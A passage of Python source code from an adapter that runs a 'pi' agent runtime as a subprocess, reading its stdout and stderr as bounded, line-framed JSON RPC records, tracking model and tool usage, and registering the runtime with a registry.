    def _close_stdin(self) -> None:
        with self._stdin_lock:
            if self._stdin_closed:
                return
            self._stdin_closed = True
            try:
                self._stdin.close()
            except Exception:  # noqa: BLE001 - best-effort close
                pass

    # -- readers ---------------------------------------------------------------

    def _read_stdout(self) -> None:
        while True:
            try:
                line, eof = read_bounded_line(self._stdout, self.max_frame_bytes)
            except RPCFrameTooLargeError as err:
                self._record_error(err)
                self._emit_event(
                    AgentEvent(
                        type="rpc.too_large",
                        kind=AgentEventKind.ERROR,
                        text=str(err),
                        data={"limit": self.max_frame_bytes},
                    )
                )
                return
            except (OSError, ValueError):
                return
            if line:
                if not line.endswith(b"\n"):
                    err = RPCProtocolError("strict LF framing required")
                    self._record_error(err)
                    self._emit_event(
                        AgentEvent(
                            type="rpc.malformed",
                            kind=AgentEventKind.ERROR,
                            text="strict LF framing required",
                            data={
                                "error": "strict LF framing required",
                                "line": _decode_line(line),
                            },
                        )
                    )
                    return
                self._handle_stdout_line(line)
            if eof:
                return

    def _handle_stdout_line(self, line: bytes) -> None:
        line = line[:-1] if line.endswith(b"\n") else line
        line = line[:-1] if line.endswith(b"\r") else line
        if not line:
            return
        text = _decode_line(line)
        try:
            record = json.loads(text)
        except (ValueError, TypeError) as err:
            self._record_error(RPCProtocolError(f"malformed rpc record: {err}"))
            self._emit_event(
                AgentEvent(
                    type="rpc.malformed",
                    kind=AgentEventKind.ERROR,
                    text=f"malformed rpc record: {err}",
                    data={"error": str(err), "line": text},
                )
            )
            return
        if not isinstance(record, dict):
            self._record_error(
                RPCProtocolError("malformed rpc record: not a JSON object")
            )
            self._emit_event(
                AgentEvent(
                    type="rpc.malformed",
                    kind=AgentEventKind.ERROR,
                    text="malformed rpc record: not a JSON object",
                    data={"error": "record is not a JSON object", "line": text},
                )
            )
            return
        record_type = record.get("type")
        record_type = record_type if isinstance(record_type, str) else ""
        if record_type == "response":
            ident = record.get("id")
            if isinstance(ident, str) and ident:
                with self._pending_lock:
                    pending = self._pending.get(ident)
                if pending is not None:
                    data = record.get("data")
                    error = record.get("error")
                    pending.put(
                        ResponseRecord(
                            id=ident,
                            type=record_type,
                            command=str(record.get("command") or ""),
                            success=bool(record.get("success")),
                            error=error if isinstance(error, str) else "",
                            data=data,
                        )
                    )
                    return
        self._account(record_type, record)
        self._emit_event(normalize_event(record_type, line))

    def _read_stderr(self) -> None:
        while True:
            try:
                frame, eof = read_bounded_line(self._stderr, self.max_frame_bytes)
            except RPCFrameTooLargeError as err:
                self._record_error(err)
                self._emit_log(
                    LogEvent(
                        stream="stderr",
                        text=f"[stderr record exceeds {self.max_frame_bytes} bytes]\n",
                    )
                )
                return
            except (OSError, ValueError):
                return
            if frame:
                self._emit_log(LogEvent(stream="stderr", text=_decode_line(frame)))
            if eof:
                return

    def _wait_process(self) -> None:
        status = ExitStatus()
        error: Optional[BaseException] = None
        try:
            result = self.proc.wait(None)
            if isinstance(result, ExitStatus):
                status = result
        except Exception as err:  # noqa: BLE001 - adapter boundary
            error = err
        if not self._closing.is_set():
            message = "pi process exited before settlement"
            if error is not None:
                message += ": " + str(error)
            elif status.code != 0:
                message += f" with exit code {status.code}"
            self._emit_event(
                AgentEvent(
                    type="rpc.exit",
                    kind=AgentEventKind.ERROR,
                    text=message,
                    data={
                        "exit_code": status.code,
                        "error": str(error) if error is not None else "",
                    },
                )
            )
        self._exited.set()
        for thread in self._readers:
            if thread is not threading.current_thread():
                thread.join(self.read_join_timeout)
        self._finish_streams()

    # -- usage / accounting ----------------------------------------------------

    def _account(self, record_type: str, record: dict[str, Any]) -> None:
        with self._usage_lock:
            if record_type == "message_start":
                message = record.get("message")
                if isinstance(message, dict) and message.get("role") == "assistant":
                    self._usage.model_calls += 1
            elif record_type == "message_end":
                message = record.get("message")
                if isinstance(message, dict) and message.get("role") == "assistant":
                    if message.get("usage") is not None:
                        add_usage(self._usage, message["usage"])
            elif record_type == "tool_execution_start":
                self._usage.tool_calls += 1
            if record.get("usage") is not None:
                add_usage(self._usage, record["usage"])

    # -- stream helpers --------------------------------------------------------

    def _record_error(self, error: RPCError) -> None:
        with self._error_lock:
            if self.protocol_error is None:
                self.protocol_error = error

    def _emit_event(self, event: AgentEvent) -> None:
        if self._streams_closed.is_set():
            return
        self._put(self._events, event)

    def _emit_log(self, event: LogEvent) -> None:
        if self._streams_closed.is_set():
            return
        self._put(self._logs, event)

    def _put(self, target: queue.Queue[Any], item: Any) -> None:
        while True:
            if self._streams_closed.is_set():
                return
            try:
                target.put(item, timeout=0.05)
                return
            except queue.Full:
                continue

    def _finish_streams(self) -> None:
        with self._streams_lock:
            if self._streams_finished:
                return
            self._streams_finished = True
            self._streams_closed.set()
        self._put_sentinel(self._events)
        self._put_sentinel(self._logs)

    @staticmethod
    def _put_sentinel(target: queue.Queue[Any]) -> None:
        # EOF must be delivered even if the queue was momentarily full.
        for _ in range(200):
            try:
                target.put(None, timeout=0.01)
                return
            except queue.Full:
                continue


# --- registration -------------------------------------------------------------


def _runtime_factory(raw: Any, starter: Any) -> Factory:
    config = Config.from_dict(raw)
    return Factory(config, starter)


def register(register_runtime: Callable[[str, object], None]) -> None:
    """Register the ``"pi"`` runtime with the given registry.

    The composition root passes ``config.register_agent_runtime``; importing
    this module has no global side effects.
    """
    register_runtime("pi", _runtime_factory)
